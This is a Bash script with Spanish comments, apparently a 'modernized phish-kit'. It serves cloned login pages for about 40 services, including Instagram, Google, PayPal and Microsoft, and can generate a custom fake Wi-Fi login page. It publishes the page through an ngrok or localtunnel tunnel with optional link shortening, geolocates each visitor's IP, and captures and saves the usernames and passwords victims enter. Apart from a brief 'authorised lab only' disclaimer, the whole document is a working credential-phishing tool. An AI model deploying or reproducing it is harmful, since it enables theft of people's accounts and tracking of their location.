#!/usr/bin/env bash
# phish-kit modernizado — solo para laboratorio/pruebas autorizadas
# Requiere: bash 4+, php, curl, jq, unzip, wget
set -Eeuo pipefail
IFS=$'\n\t'

# ─────────────────────────── Configuración ───────────────────────────
readonly SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
readonly SITES_DIR="${SCRIPT_DIR}/sites"
readonly NGROK_BIN="${SCRIPT_DIR}/ngrok"
readonly PHP_PORT="${PHP_PORT:-5555}"
readonly NGROK_API="http://127.0.0.1:4040/api/tunnels"
readonly NGROK_TIMEOUT="${NGROK_TIMEOUT:-25}"
readonly LT_TIMEOUT="${LT_TIMEOUT:-15}"

# ─────────────────────────── Colores ───────────────────────────
readonly R='\e[0m' G='\e[1;92m' Y='\e[1;93m' RD='\e[1;91m' B='\e[1;77m' C='\e[1;96m'
c()  { printf '%b%s%b' "${1}" "${2}" "${R}"; }
ok() { printf '%b[%b*%b]%b %s\n' "$G" "$R" "$G" "$R" "$1"; }
warn(){ printf '%b[%b!%b]%b %s\n' "$Y" "$R" "$Y" "$R" "$1" >&2; }
err(){ printf '%b[%b-%b]%b %s\n' "$RD" "$R" "$RD" "$R" "$1" >&2; }
hr() { printf '%b%s%b\n' "$C" "$(printf '─%.0s' {1..60})" "$R"; }

# ─────────────────────────── Utilidades ───────────────────────────
require_cmd() {
  local missing=()
  for cmd in "$@"; do command -v "$cmd" >/dev/null 2>&1 || missing+=("$cmd"); done
  if ((${#missing[@]})); then
    err "Faltan dependencias: ${missing[*]}"
    err "Instala con: apt install ${missing[*]}  (o pkg install en Termux)"
    exit 1
  fi
}

have() { command -v "$1" >/dev/null 2>&1; }

ask() { # ask <prompt> <default> -> echo valor
  local prompt="$1" def="${2:-}" ans
  read -rp "$(printf '%b[%b*%b]%b %s%s: ' "$G" "$R" "$G" "$R" "$prompt" "${def:+ [$def]}")" ans
  printf '%s' "${ans:-$def}"
}

# ─────────────────────────── Catálogo de plantillas ───────────────────────────
# Mapa número -> nombre de carpeta en sites/
declare -A TEMPLATES=(
  [1]=instagram   [2]=facebook    [3]=snapchat    [4]=twitter     [5]=github
  [6]=google      [7]=origin      [8]=yahoo       [9]=linkedin    [10]=protonmail
  [11]=wordpress  [12]=microsoft  [13]=instafollowers [14]=pinterest [15]=apple
  [16]=verizon    [17]=dropbox    [18]=line       [19]=shopify    [20]=messenger
  [21]=gitlab     [22]=twitch     [23]=myspace    [24]=badoo      [25]=vk
  [26]=yandex     [27]=devianart  [28]=wifi       [29]=paypal     [30]=steam
  [31]=tiktok     [32]=playstation [33]=shopping  [34]=amazon     [35]=icloud
  [36]=spotify    [37]=netflix    [38]=reddit     [39]=stackoverflow [40]=create
)

# ─────────────────────────── Banner / menú ───────────────────────────
banner() {
  hr
  printf '%b  PHISH-KIT %b  —  nocturne-cybersecurity\n' "$G" "$R"
  printf '%b  Desarrolladores no asumen responsabilidad por mal uso.%b\n' "$Y" "$R"
  hr
}

menu() {
  banner
  local i name row=()
  for i in $(seq 1 39); do
    row+=("$(printf '%b[%02d]%b %-14s' "$B" "$i" "$R" "${TEMPLATES[$i]}")")
    if ((( ${#row[@]} % 3 ))); then :; else
      printf '  %s %s %s\n' "${row[0]}" "${row[1]}" "${row[2]}"; row=()
    fi
  done
  ((${#row[@]})) && printf '  %s %s %s\n' "${row[0]:-}" "${row[1]:-}" "${row[2]:-}"
  printf '  %b[40]%b %-14s\n\n' "$B" "$R" "${TEMPLATES[40]}"
}

# ─────────────────────────── Crear página custom ───────────────────────────
createpage() {
  local dir="${SITES_DIR}/create"
  mkdir -p "$dir"
  local cap1 cap2 user pass sub
  cap1=$(ask "Título 1" "Wi-fi Session Expired")
  cap2=$(ask "Título 2" "Please login again.")
  user=$(ask "Campo usuario" "Username:")
  pass=$(ask "Campo contraseña" "Password:")
  sub=$(ask "Botón submit" "Log-In")

  cat > "${dir}/login.html" <<EOF
<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>${cap1}</title></head>
<body style="background:#333;color:#fff;font-family:sans-serif">
<center><h2>${cap1}<br><br>${cap2}</h2>
<form method="POST" action="login.php">
  <label>${user}</label><input type="text" name="username" maxlength="64"><br>
  <label>${pass}</label><input type="password" name="password" maxlength="64"><br><br>
  <input type="submit" value="${sub}">
</form></center>
</body></html>
EOF
  ok "Página creada en ${dir}/login.html"
}

# ─────────────────────────── Descarga ngrok ───────────────────────────
download_ngrok() {
  [[ -x "$NGROK_BIN" ]] && return 0
  ok "Descargando ngrok..."
  local arch url tmp
  arch=$(uname -m)
  case "$arch" in
    aarch64|arm64) url="https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-linux-arm64.tgz" ;;
    armv7*|armv8l) url="https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-linux-arm.tgz" ;;
    x86_64)        url="https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-linux-amd64.tgz" ;;
    i?86)          url="https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-linux-386.tgz" ;;
    *) err "Arquitectura no soportada: $arch"; return 1 ;;
  esac
  tmp=$(mktemp -d)
  if ! curl -fsSL "$url" -o "${tmp}/ngrok.tgz"; then
    err "Fallo la descarga de ngrok. Verifica red/firewall."
    rm -rf "$tmp"; return 1
  fi
  tar -xzf "${tmp}/ngrok.tgz" -C "$tmp"
  install -m 0755 "${tmp}/ngrok" "$NGROK_BIN"
  rm -rf "$tmp"
  ok "ngrok instalado en ${NGROK_BIN}"
  warn "Si ngrok pide authtoken: $NGROK_BIN config add-authtoken <TOKEN>"
}

# ─────────────────────────── Túnel ngrok ───────────────────────────
start_ngrok() {
  download_ngrok || return 1
  ok "Iniciando PHP en 127.0.0.1:${PHP_PORT}..."
  ( cd "${SITES_DIR}/${server}" && php -S "127.0.0.1:${PHP_PORT}" >/dev/null 2>&1 ) &
  local php_pid=$!

  ok "Iniciando ngrok..."
  "$NGROK_BIN" http "${PHP_PORT}" --log=stdout >/dev/null 2>&1 &
  local ngrok_pid=$!

  # Poll al API local hasta obtener URL pública o agotar timeout
  local link="" i
  for ((i=0; i<NGROK_TIMEOUT; i++)); do
    link=$(curl -fsS "$NGROK_API" 2>/dev/null | jq -r '.tunnels[0].public_url // empty' 2>/dev/null || true)
    [[ -n "$link" ]] && break
    sleep 1
  done

  if [[ -z "$link" ]]; then
    err "ngrok no devolvió URL en ${NGROK_TIMEOUT}s."
    err "Diagnóstico: $NGROK_BIN diagnose"
    kill "$php_pid" "$ngrok_pid" 2>/dev/null || true
    return 1
  fi

  ok "Enlace público: ${link}"
  # Acortador opcional (Bitly solo si hay token)
  if [[ -n "${BITLY_TOKEN:-}" ]]; then
    local short
    short=$(curl -fsS -H "Authorization: Bearer ${BITLY_TOKEN}" \
      -H "Content-Type: application/json" \
      -d "{\"long_url\":\"${link}\"}" \
      https://api-ssl.bitly.com/v4/shorten 2>/dev/null | jq -r '.link // empty' || true)
    [[ -n "$short" ]] && ok "Enlace corto: ${short}"
  fi
  checkfound
}

# ─────────────────────────── Túnel localtunnel ───────────────────────────
start_localtunnel() {
  require_cmd lt
  ok "Iniciando PHP en 127.0.0.1:${PHP_PORT}..."
  ( cd "${SITES_DIR}/${server}" && php -S "127.0.0.1:${PHP_PORT}" >/dev/null 2>&1 ) &

  ok "Iniciando localtunnel..."
  local log; log=$(mktemp)
  lt --port "${PHP_PORT}" >"$log" 2>&1 &
  local lt_pid=$!

  local link="" i
  for ((i=0; i<LT_TIMEOUT; i++)); do
    link=$(grep -oE 'https://[^ ]+\.loca\.lt' "$log" | head -n1 || true)
    [[ -n "$link" ]] && break
    sleep 1
  done
  if [[ -z "$link" ]]; then
    err "localtunnel no devolvió URL (servicio inestable)."
    tail -n5 "$log" >&2 || true
    kill "$lt_pid" 2>/dev/null || true
    rm -f "$log"
    return 1
  fi
  ok "Enlace público: ${link}"
  checkfound
}

# ─────────────────────────── Captura de IP ───────────────────────────
catch_ip() {
  local ipfile="${SITES_DIR}/${server}/ip.txt"
  [[ -f "$ipfile" ]] || return 0
  local ip ua data
  ip=$(grep -a -m1 'IP:' "$ipfile" | awk '{print $2}' | tr -d '\r' || true)
  ua=$(grep -a -m1 'User-Agent:' "$ipfile" | cut -d'"' -f2 || true)
  data=$(curl -fsS "https://ipinfo.io/${ip}/json" 2>/dev/null || echo '{}')

  local cn re ct post loc org tz gm
  cn=$(jq -r '.country // "?"'   <<<"$data")
  re=$(jq -r '.region  // "?"'   <<<"$data")
  ct=$(jq -r '.city    // "?"'   <<<"$data")
  post=$(jq -r '.postal // "?"'  <<<"$data")
  loc=$(jq -r '.loc     // "?"'  <<<"$data")
  org=$(jq -r '.org     // "?"'  <<<"$data")
  tz=$(jq -r '.timezone// "?"'   <<<"$data")
  gm="https://www.google.com/maps/search/?api=1&query=${loc// /}"

  printf '%b[%b*%b]%b IP: %s\n'      "$Y" "$R" "$B" "$R" "$ip"
  printf '%b[%b*%b]%b UA: %s\n'      "$Y" "$R" "$B" "$R" "$ua"
  printf '%b[%b*%b]%b País: %s / Región: %s / Ciudad: %s\n' "$Y" "$R" "$B" "$R" "$cn" "$re" "$ct"
  printf '%b[%b*%b]%b Maps: %s\n'    "$Y" "$R" "$B" "$R" "$gm"
  printf '%b[%b*%b]%b ISP: %s / TZ: %s\n' "$Y" "$R" "$B" "$R" "$org" "$tz"

  cat "$ipfile" >> "${SITES_DIR}/${server}/saved.ip.txt"
  rm -f "$ipfile"
  getcredentials
}

# ─────────────────────────── Captura de credenciales ───────────────────────────
catch_cred() {
  local f="${SITES_DIR}/${server}/usernames.txt"
  local acc pass
  acc=$(grep -m1 -o 'Account:.*' "$f" | cut -d' ' -f2 || true)
  pass=$(grep -m1 -o 'Pass:.*'   "$f" | cut -d':' -f2- | tr -d '\r' || true)
  printf '%b[%b*%b]%b Cuenta:  %s\n'  "$Y" "$R" "$B" "$R" "$acc"
  printf '%b[%b*%b]%b Password:%s\n'  "$Y" "$R" "$B" "$R" "$pass"
  cat "$f" >> "${SITES_DIR}/${server}/saved.usernames.txt"
  rm -f "$f"
  ok "Guardado en sites/${server}/saved.usernames.txt"
  cleanup
  exit 0
}

getcredentials() {
  ok "Esperando credenciales..."
  local f="${SITES_DIR}/${server}/usernames.txt"
  while [[ ! -f "$f" ]]; do sleep 1; done
  ok "Credenciales capturadas"
  catch_cred
}

checkfound() {
  ok "Esperando que la víctima abra el enlace..."
  local f="${SITES_DIR}/${server}/ip.txt"
  while [[ ! -f "$f" ]]; do sleep 1; done
  ok "IP capturada"
  catch_ip
}

# ─────────────────────────── Cleanup ───────────────────────────
cleanup() {
  pkill -f "php -S 127.0.0.1:${PHP_PORT}" 2>/dev/null || true
  pkill -f "${NGROK_BIN} http" 2>/dev/null || true
  pkill -f "lt --port ${PHP_PORT}" 2>/dev/null || true
}
trap cleanup EXIT INT TERM

# ─────────────────────────── Flujo principal ───────────────────────────
usage() {
  cat <<EOF
Uso: $0 [-s servidor] [-t ngrok|localtunnel] [-h]

  -s  Nombre de plantilla (ej: instagram, facebook, create)
  -t  Método de túnel (ngrok | localtunnel)
  -h  Esta ayuda

Variables de entorno:
  BITLY_TOKEN   Token de Bitly para acortar el enlace (opcional)
  PHP_PORT      Puerto PHP local (default 5555)
EOF
}

main() {
  require_cmd php curl jq
  mkdir -p "$SITES_DIR"

  local server="" tunnel=""
  while getopts ":s:t:h" opt; do
    case "$opt" in
      s) server="$OPTARG" ;;
      t) tunnel="$OPTARG" ;;
      h) usage; exit 0 ;;
      \?) err "Opción inválida: -$OPTARG"; usage; exit 1 ;;
    esac
  done
  shift $((OPTIND-1))

  if [[ -z "$server" ]]; then
    menu
    local opt
    read -rp "$(printf '%b[%b*%b]%b Opción: ' "$G" "$R" "$G" "$R")" opt
    [[ "$opt" =~ ^[0-9]+$ ]] && [[ -n "${TEMPLATES[$opt]:-}" ]] || { err "Opción inválida"; exit 1; }
    server="${TEMPLATES[$opt]}"
  fi

  if [[ "$server" == "create" ]]; then
    createpage
  fi

  [[ -d "${SITES_DIR}/${server}" ]] || { err "No existe la plantilla: ${SITES_DIR}/${server}"; exit 1; }

  if [[ -z "$tunnel" ]]; then
    printf '1) ngrok\n2) localtunnel\n'
    read -rp "$(printf '%b[%b*%b]%b Túnel: ' "$G" "$R" "$G" "$R")" opt
    case "$opt" in 1) tunnel=ngrok;; 2) tunnel=localtunnel;; *) err "Opción inválida"; exit 1;; esac
  fi

  case "$tunnel" in
    ngrok)       start_ngrok ;;
    localtunnel) start_localtunnel ;;
    *) err "Túnel desconocido: $tunnel"; exit 1 ;;
  esac
}

main "$@"